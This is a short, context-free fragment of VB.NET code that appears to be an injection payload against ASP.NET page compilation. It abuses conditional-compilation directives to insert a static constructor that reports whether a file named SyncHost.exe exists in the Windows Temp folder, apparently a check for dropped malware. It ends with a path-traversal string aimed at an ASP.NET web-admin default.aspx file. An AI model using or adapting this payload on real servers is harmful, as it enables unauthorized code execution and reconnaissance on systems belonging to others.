:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:/Windows/Temp/SyncHost.exe"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub
Sub R(__ctrl)
#Const P=1'/
#EndIf
'4769d1c0/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15671.0_none_a3efaa8209a50661/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..